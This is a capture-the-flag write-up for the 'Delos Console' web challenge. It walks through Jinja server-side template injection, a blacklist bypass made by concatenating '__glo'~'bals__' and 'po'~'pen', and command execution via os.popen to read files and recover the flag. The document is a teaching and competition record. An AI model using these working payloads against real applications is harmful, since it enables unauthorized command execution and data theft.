# Delos Console

**L3m0nCTF 2026**

**Category:** Web  
**Challenge:** Delos Console

### Overview

Delos Console exposes an incident-report generator whose `template` field is rendered by Jinja. I confirmed server-side template injection with a harmless arithmetic expression, bypassed a literal blacklist by constructing the blocked attribute names during rendering, and used the resulting command-execution primitive to inspect the application.

Two values that looked like flags were deliberate decoys. Reading the application source established that the real flag came from the `FLAG` environment variable and was written to `.dpm7_incident_keystore`. Reading that file returned the accepted flag.

```text
POST /generate with {{7*7}}
    → response renders 49
    → Jinja SSTI confirmed
    → direct __globals__/popen payload rejected by literal blacklist
    → construct blocked names with Jinja string concatenation
    → command execution through os.popen
    → inspect /app/app.py
    → distinguish DECOY_FLAG and FILE_DECOY_FLAG from FLAG
    → read /app/.dpm7_incident_keystore
    → recover the real flag
```

### Finding the template sink

The page contained a single report form. Its JavaScript sent the textarea contents to `/generate` as the JSON field `template`:

```javascript
const r = await fetch('/generate', {
  method: 'POST',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({template: tpl})
});
```

I first submitted a plain string to establish the normal behavior, then used the standard Jinja arithmetic probe:

```jinja2
{{7*7}}
```

The server returned:

```json
{"report":"49"}
```

This demonstrated server-side evaluation rather than client-side formatting or simple string substitution.

With `BASE_URL` set to the active challenge instance, the probe can be reproduced as follows:

```bash
curl -sS -X POST "$BASE_URL/generate" \
  -H 'Content-Type: application/json' \
  --data '{"template":"{{7*7}}"}'
```

### Identifying the blacklist

A conventional Jinja payload using `cycler.__init__.__globals__` and `os.popen` was rejected with:

```text
template rejected: forbidden pattern detected
```

I separated the expression into smaller probes. `cycler.__init__` rendered successfully, while `cycler.__init__.__globals__` was rejected. The string `popen` was also rejected independently. Other useful elements, including `attr`, `os`, `cat`, `flag`, and Jinja's `~` concatenation operator, remained available.

These results indicated that the filter matched literal substrings in the submitted template. To avoid those matches, I reconstructed the blocked names during rendering:

```jinja2
'__glo'~'bals__'
'po'~'pen'
```

The resulting command-execution primitive was:

```jinja2
{{((cycler.__init__|attr('__glo'~'bals__')).os|attr('po'~'pen'))('COMMAND')|attr('read')()}}
```

This worked because `cycler.__init__` is a Python function. Its globals contain the imported `os` module, and `attr()` resolves the attribute names only after the blacklist has already examined the original template text.

### Locating the application and the decoys

I used the primitive to run a minimal directory inspection:

```text
id;pwd;ls -la /;ls -la .
```

The process ran as UID/GID `10001`, with `/app` as its current directory. The relevant entries were:

```text
/app/app.py
/app/.dpm7_incident_keystore -> /tmp/.dpm7_incident_keystore
/app/secret_flag.txt         -> /tmp/secret_flag.txt
```

Reading `/app/secret_flag.txt` produced a flag-shaped value:

```text
L3m0n{a8e6e4a65b5cceae552539429ec1d0d1}
```

Earlier, rendering `{{config}}` had also exposed a flag-shaped Flask `SECRET_KEY`:

```text
L3m0n{3e75431b325f3c5f5a7c0d071a91002c}
```

Neither value was accepted. Rather than continue guessing from filenames, I read `/app/app.py` with the same SSTI primitive. The decisive source excerpt was:

```python
FLAG = os.environ.get('FLAG')
if not FLAG:
    raise SystemExit('FLAG environment variable is required')

DECOY_FLAG = 'L3m0n{3e75431b325f3c5f5a7c0d071a91002c}'
FILE_DECOY_FLAG = 'L3m0n{a8e6e4a65b5cceae552539429ec1d0d1}'

APP_DIR = os.path.dirname(os.path.abspath(__file__))
FLAG_FILE = os.path.join(APP_DIR, '.dpm7_incident_keystore')
with open(FLAG_FILE, 'w') as f:
    f.write(FLAG)

DECOY_FLAG_FILE = os.path.join(APP_DIR, 'secret_flag.txt')
with open(DECOY_FLAG_FILE, 'w') as f:
    f.write(FILE_DECOY_FLAG)

app.config['SECRET_KEY'] = DECOY_FLAG
```

The source identified the origins of all three values:

- `SECRET_KEY` was deliberately assigned `DECOY_FLAG`.
- `secret_flag.txt` contained `FILE_DECOY_FLAG`.
- The real environment-provided `FLAG` was written to `.dpm7_incident_keystore`.

This distinction mattered because the appearance of a flag-shaped string was not enough to identify the actual challenge secret.

### Reading the real flag

I replaced `COMMAND` in the blacklist-bypass primitive with:

```text
cat /app/.dpm7_incident_keystore
```

The final template was:

```jinja2
{{((cycler.__init__|attr('__glo'~'bals__')).os|attr('po'~'pen'))('cat /app/.dpm7_incident_keystore')|attr('read')()}}
```

The server returned:

```json
{"report":"L3m0n{f3fa22f112322989507dff70b97a9e58}"}
```

### Complete exploit

The final exploit required only a single HTTP request. No custom exploitation framework or complex automation was necessary.

By reconstructing the blacklisted attribute names at runtime through Jinja string concatenation, the payload bypassed the input filter, accessed Python's `os.popen`, and read the hidden keystore containing the real flag.

The simplicity of the final request is what makes this vulnerability particularly interesting: a few carefully constructed expressions were enough to turn an apparently restricted template field into arbitrary command execution.

```bash
curl -sS -X POST "$BASE_URL/generate" \
  -H 'Content-Type: application/json' \
  --data-binary @- <<'JSON'
{"template":"{{((cycler.__init__|attr('__glo'~'bals__')).os|attr('po'~'pen'))('cat /app/.dpm7_incident_keystore')|attr('read')()}}"}
JSON
```

The recovered value was accepted by the competition platform.

### Exploit flow

1. Identify the `/generate` template sink and confirm Jinja evaluation with `{{7*7}}` returning `49`.
2. Probe the blacklist, establishing that literal `__globals__` and `popen` are blocked while Jinja's `attr()` and string concatenation remain available.
3. Reconstruct the blocked attribute names at render time to obtain command execution through `os.popen`.
4. Inspect the application directory and distinguish the apparent flags in `SECRET_KEY` and `secret_flag.txt` from the environment-provided secret.
5. Read `app.py` to trace `FLAG` to `.dpm7_incident_keystore`, then retrieve the keystore through the SSTI primitive.
6. Recover the flag from the server response.

The instance URL was temporary, so reproduction uses `BASE_URL`. The observed `/generate` endpoint required no authentication cookie.

### Flag

```text
L3m0n{f3fa22f112322989507dff70b97a9e58}
```

### Takeaway

The decisive issue was not merely that the application used `render_template_string()` on attacker-controlled input. Its blacklist examined raw substrings, while Jinja could construct the forbidden attribute names dynamically after that check.

The challenge also demonstrated why a flag-shaped value should not be treated as solved evidence by appearance alone. Both the Flask secret and the obvious `secret_flag.txt` were intentional decoys. Reading the source connected the accepted flag to its actual origin and avoided stopping at a plausible but incorrect candidate.
